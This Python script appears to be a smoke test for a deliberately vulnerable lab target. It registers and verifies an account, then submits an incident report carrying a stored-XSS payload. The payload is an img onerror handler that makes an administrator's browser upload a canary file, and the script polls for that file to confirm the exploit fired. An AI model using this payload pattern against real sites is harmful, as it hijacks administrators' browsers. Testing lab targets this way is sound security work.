#!/usr/bin/env python3
import os
import time
import uuid
import requests

BASE = os.environ.get("TARGET_URL", "http://blackout-ops-target:1337").rstrip("/")
session = requests.Session()

def gql(query, variables=None):
    response = session.post(
        BASE + "/graphql",
        json={"query": query, "variables": variables or {}},
        timeout=15
    )
    response.raise_for_status()
    result = response.json()
    assert "errors" not in result, result.get("errors")
    return result["data"]

email = "bot-smoke-" + uuid.uuid4().hex[:8] + "@blackout.ttp"
password = "Blackout-Ops-2026"

user = gql(
    "mutation($email:String!,$password:String!){register(email:$email,password:$password){id email inviteCode verified}}",
    {"email": email, "password": password}
)["register"]
assert user["verified"] is False

login = gql(
    "mutation($email:String!,$password:String!){login(email:$email,password:$password){id verified}}",
    {"email": email, "password": password}
)["login"]
assert login["verified"] is False

verified = gql(
    "mutation($code:String!){verifyAccount(inviteCode:$code){id verified}}",
    {"code": user["inviteCode"]}
)["verifyAccount"]
assert verified["verified"] is True

proof_name = "admin-browser-" + uuid.uuid4().hex[:10] + ".jpg"
details = (
    '<img src=x onerror="(async()=>{'
    'const data=new FormData();'
    'data.append(\\'file\\',new Blob([\\'ADMIN_BROWSER_CANARY\\'],{type:\\'image/jpeg\\'}),\\''
    + proof_name +
    '\\');'
    'await fetch(\\'/upload\\',{method:\\'POST\\',body:data});'
    'location.href=\\'/dashboard\\';'
    '})()">'
)

report = gql(
    "mutation($title:String!,$details:String!,$url:String){submitIncidentReport(title:$title,details:$details,evidenceUrl:$url){id status}}",
    {
        "title": "Administrator review smoke test",
        "details": details,
        "url": "http://127.0.0.1:1337/admin"
    }
)["submitIncidentReport"]
assert report["status"] == "PENDING"

deadline = time.time() + 45
while time.time() < deadline:
    response = requests.get(BASE + "/files/" + proof_name, timeout=10)
    if response.status_code == 200:
        assert response.text == "ADMIN_BROWSER_CANARY", response.text
        print("BLACKOUT OPS ADMIN-BROWSER STORED-XSS SMOKE PASS")
        raise SystemExit(0)
    time.sleep(1)

raise SystemExit("Admin browser did not create the public proof file")
